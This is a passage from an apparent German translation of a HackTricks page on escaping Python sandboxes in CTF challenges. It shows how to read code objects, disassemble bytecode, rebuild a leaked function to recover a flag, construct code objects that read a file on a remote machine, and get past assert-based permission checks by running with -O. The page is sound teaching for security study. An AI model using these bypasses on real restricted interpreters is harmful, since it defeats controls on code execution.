(None, 1, 'secretcode', 'some', 'array', 'THIS-IS-THE-FALG!', 'Nope')

c.co_consts #Remember that the exec mode in compile() generates a bytecode that finally returns None.
(5, 'text', <code object f at 0x7f9ca0133540, file "", line 4>, 'f', None

# co_names: Names used by the bytecode which can be global variables, functions, and classes or also attributes loaded from objects.
get_flag.__code__.co_names
()

c.co_names
('a', 'b', 'f')


#co_varnames: Local names used by the bytecode (arguments first, then the local variables)
get_flag.__code__.co_varnames
('some_input', 'var1', 'var2', 'var3')

#co_cellvars: Nonlocal variables These are the local variables of a function accessed by its inner functions.
get_flag.__code__.co_cellvars
()

#co_freevars: Free variables are the local variables of an outer function which are accessed by its inner function.
get_flag.__code__.co_freevars
()

#Get bytecode
get_flag.__code__.co_code
'd\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S'
```

### <span class="translation-source-anchor" id="disassembly-a-function"></span>**Eine Funktion disassemblieren**

```python
import dis
dis.dis(get_flag)
  2           0 LOAD_CONST               1 (1)
              3 STORE_FAST               1 (var1)

  3           6 LOAD_CONST               2 ('secretcode')
              9 STORE_FAST               2 (var2)

  4          12 LOAD_CONST               3 ('some')
             15 LOAD_CONST               4 ('array')
             18 BUILD_LIST               2
             21 STORE_FAST               3 (var3)

  5          24 LOAD_FAST                0 (some_input)
             27 LOAD_FAST                2 (var2)
             30 COMPARE_OP               2 (==)
             33 POP_JUMP_IF_FALSE       40

  6          36 LOAD_CONST               5 ('THIS-IS-THE-FLAG!')
             39 RETURN_VALUE

  8     >>   40 LOAD_CONST               6 ('Nope')
             43 RETURN_VALUE
             44 LOAD_CONST               0 (None)
             47 RETURN_VALUE
```

Beachte: **Wenn du `dis` in der Python-Sandbox nicht importieren kannst** , kannst du den **Bytecode** der Funktion (`get_flag.func_code.co_code`) abrufen und ihn lokal **disassemblieren** . Du siehst nicht den Inhalt der geladenen Variablen (`LOAD_CONST`), aber du kannst ihn anhand von (`get_flag.func_code.co_consts`) erschließen, denn `LOAD_CONST` gibt auch den Offset der geladenen Variable an.

```python
dis.dis('d\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S')
          0 LOAD_CONST          1 (1)
          3 STORE_FAST          1 (1)
          6 LOAD_CONST          2 (2)
          9 STORE_FAST          2 (2)
         12 LOAD_CONST          3 (3)
         15 LOAD_CONST          4 (4)
         18 BUILD_LIST          2
         21 STORE_FAST          3 (3)
         24 LOAD_FAST           0 (0)
         27 LOAD_FAST           2 (2)
         30 COMPARE_OP          2 (==)
         33 POP_JUMP_IF_FALSE    40
         36 LOAD_CONST          5 (5)
         39 RETURN_VALUE
    >>   40 LOAD_CONST          6 (6)
         43 RETURN_VALUE
         44 LOAD_CONST          0 (0)
         47 RETURN_VALUE
```

## <span class="translation-source-anchor" id="compiling-python"></span>Python kompilieren

Stellen wir uns nun vor, dass du irgendwie **Informationen über eine Funktion ausgeben kannst, die du nicht ausführen kannst** , sie aber **ausführen** **musst** .\
Wie im folgenden Beispiel **kannst du auf das Codeobjekt** dieser Funktion zugreifen, aber allein durch das Lesen der Disassemblierung **weißt du nicht, wie du die Flagge berechnest** (_stell dir eine komplexere Funktion `calc_flag` vor_).<sup>[[3]](#references)</sup>

```python
def get_flag(some_input):
    var1=1
    var2="secretcode"
    var3=["some","array"]
    def calc_flag(flag_rot2):
        return ''.join(chr(ord(c)-2) for c in flag_rot2)
    if some_input == var2:
        return calc_flag("VjkuKuVjgHnci")
    else:
        return "Nope"
```

### <span class="translation-source-anchor" id="creating-the-code-object"></span>Das Codeobjekt erstellen

Zunächst müssen wir wissen, **wie man ein Codeobjekt erstellt und ausführt** , damit wir eines erstellen können, um unsere geleakte Funktion auszuführen:

```python
code_type = type((lambda: None).__code__)
# Check the following hint if you get an error in calling this
code_obj = code_type(co_argcount, co_kwonlyargcount,
               co_nlocals, co_stacksize, co_flags,
               co_code, co_consts, co_names,
               co_varnames, co_filename, co_name,
               co_firstlineno, co_lnotab, freevars=None,
               cellvars=None)

# Execution
eval(code_obj) #Execute as a whole script

# If you have the code of a function, execute it
mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
```

> [!TIP]
> Je nach Python-Version können die **Parameter** von `code_type` eine **andere Reihenfolge** haben. Am besten findest du die Reihenfolge der Parameter in deiner Python-Version heraus, indem du Folgendes ausführst:
>
> ```
> import types
> types.CodeType.__doc__
> 'code(argcount, posonlyargcount, kwonlyargcount, nlocals, stacksize,\n      flags, codestring, constants, names, varnames, filename, name,\n      firstlineno, lnotab[, freevars[, cellvars]])\n\nCreate a code object.  Not for the faint of heart.'
> ```

### <span class="translation-source-anchor" id="recreating-a-leaked-function"></span>Eine geleakte Funktion rekonstruieren

> [!WARNING]
> Im folgenden Beispiel entnehmen wir alle Daten, die zur Rekonstruktion der Funktion benötigt werden, direkt aus dem Codeobjekt der Funktion. In einem **praktischen Beispiel**: Alle **Werte** , die zum Ausführen der Funktion **`code_type`** benötigt werden, sind das, was **du auslesen musst**.

```python
fc = get_flag.__code__
# In a real situation the values like fc.co_argcount are the ones you need to leak
code_obj = code_type(fc.co_argcount, fc.co_kwonlyargcount, fc.co_nlocals, fc.co_stacksize, fc.co_flags, fc.co_code, fc.co_consts, fc.co_names, fc.co_varnames, fc.co_filename, fc.co_name, fc.co_firstlineno, fc.co_lnotab, cellvars=fc.co_cellvars, freevars=fc.co_freevars)

mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
#ThisIsTheFlag
```

### <span class="translation-source-anchor" id="bypass-defenses"></span>Schutzmaßnahmen umgehen

In den vorherigen Beispielen am Anfang dieses Beitrags siehst du, **wie du mit der Funktion `compile` beliebigen Python-Code ausführst**. Das ist interessant, weil du **ganze Skripte** mit Schleifen und allem in einer **einzigen Zeile** ausführen kannst (und dasselbe auch mit **`exec`** tun könntest).\
Jedenfalls kann es manchmal nützlich sein, auf einem lokalen Rechner ein **kompiliertes Objekt** zu **erstellen** und es auf dem **CTF-Rechner** auszuführen (zum Beispiel, weil uns im CTF die Funktion `compiled` nicht zur Verfügung steht).

Kompilieren wir zum Beispiel manuell eine Funktion, die _./poc.py_ liest, und führen sie aus:

```python
#Locally
def read():
    return open("./poc.py",'r').read()

read.__code__.co_code
't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
```

```python
#On Remote
function_type = type(lambda: None)
code_type = type((lambda: None).__code__) #Get <type 'type'>
consts = (None, "./poc.py", 'r')
bytecode = 't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
names = ('open','read')

# And execute it using eval/exec
eval(code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ()))

#You could also execute it directly
mydict = {}
mydict['__builtins__'] = __builtins__
codeobj = code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ())
function_type(codeobj, mydict, None, None, None)()
```

Wenn du nicht auf `eval` oder `exec` zugreifen kannst, könntest du eine **geeignete Funktion** erstellen. Ihr direkter Aufruf schlägt jedoch normalerweise mit folgender Meldung fehl: _Konstruktor im eingeschränkten Modus nicht zugänglich_. Daher benötigst du eine **Funktion außerhalb der eingeschränkten Umgebung, die diese Funktion aufruft.**

```python
#Compile a regular print
ftype = type(lambda: None)
ctype = type((lambda: None).func_code)
f = ftype(ctype(1, 1, 1, 67, '|\x00\x00GHd\x00\x00S', (None,), (), ('s',), 'stdin', 'f', 1, ''), {})
f(42)
```

## <span class="translation-source-anchor" id="decompiling-compiled-python"></span>Kompilierten Python-Code dekompilieren

Mit Tools wie [**https://www.decompiler.com/**](https://www.decompiler.com) lässt sich **kompilierter Python-Code** dekompilieren.

**Sieh dir dieses Tutorial an**:


{{#ref}}
../../basic-forensic-methodology/specific-software-file-type-tricks/.pyc.md
{{#endref}}

## <span class="translation-source-anchor" id="misc-python"></span>Verschiedenes zu Python

### <span class="translation-source-anchor" id="assert"></span>Assert-Anweisungen

Mit Optimierungen ausgeführter Python-Code, die über den Parameter `-O` aktiviert werden, entfernt assert-Anweisungen und jeglichen Code, der vom Wert von **debug** abhängt.\
Daher lassen sich Prüfungen wie die folgende umgehen:<sup>[[6]](#references)</sup>

```python
def check_permission(super_user):
    try:
        assert(super_user)
        print("\nYou are a super user\n")
    except AssertionError:
        print(f"\nNot a Super User!!!\n")
```

werden umgangen

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Pyjail](https://lbarman.ch/blog/pyjail/)
- [2] [Python-Sandbox umgehen – CTF Wiki](https://ctf-wiki.github.io/ctf-wiki/pwn/linux/sandbox/python-sandbox-escape/)
- [3] [Eine Python-Sandbox umgehen (Bericht zum NdH-Qualifikationswettbewerb 2013)](https://blog.delroth.net/2013/03/escaping-a-python-sandbox-ndh-2013-quals-writeup/)
- [4] [Python-„Sandbox“ umgehen](https://gynvael.coldwind.pl/n/python_sandbox_escape)
- [5] [Eval ist wirklich gefährlich](https://nedbatchelder.com/blog/201206/eval_really_is_dangerous.html)
- [6] [Wie Assert-Anweisungen dich zum Opfer eines Hackerangriffs machen können](https://infosecwriteups.com/how-assertions-can-get-you-hacked-da22c84fb8f6)
- [7] [CVE-2023-33733 (ReportLab rl_safe_eval: RCE durch Ausdrucksauswertung) – NVD](https://nvd.nist.gov/vuln/detail/cve-2023-33733)
- [8] [c53elyas/CVE-2023-33733 PoC und Bericht](https://github.com/c53elyas/CVE-2023-33733)
- [9] [0xdf: University (HTB) – RCE durch Ausnutzen von xhtml2pdf/ReportLab CVE-2023-33733](https://0xdf.gitlab.io/2025/08/09/htb-university.html)
- [10] [0xdf: HTB Interpreter – Mirth Connect XStream RCE, Mirth-Hash-Cracking und Privilegienausweitung durch Flask-f-String-Eval](https://0xdf.gitlab.io/2026/05/30/htb-interpreter.html)
- [11] [SECCON CTF 2022 Quals: Lösungsberichte der Autoren (Englisch)](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy)
- [12] [Anatomie einer LLM-RCE – CyberArk Threat Research Blog](https://www.cyberark.com/resources/threat-research-blog/anatomy-of-an-llm-rce)
- [13] [BuckeyeCTF 2024: Lösungsberichte der Autoren](https://corgi.rip/posts/buckeye-writeups/)
- [14] [GeeksforGeeks – Sicherheitslücke in str.format() in Python](https://www.geeksforgeeks.org/vulnerability-in-str-format-in-python/)
- [15] [ur4ndom – GCTF 2022-Baumkiste](https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/)
- [16] [checkoway.net – Gedanken – Pickle](https://checkoway.net/musings/pickle)
- [17] [Die AWS-MCP-Python-Sandbox knacken](https://xplo1t-sec.github.io/posts/breaking-the-aws-mcp-python-sandbox/)
- [18] [PEP 634 – Struktureller Musterabgleich: Spezifikation](https://peps.python.org/pep-0634/#class-patterns)
- [19] [Python-Dokumentation – Integrierte Funktionen: `eval()` und `str()`](https://docs.python.org/3/library/functions.html)

{{#include ../../../banners/hacktricks-training.md}}
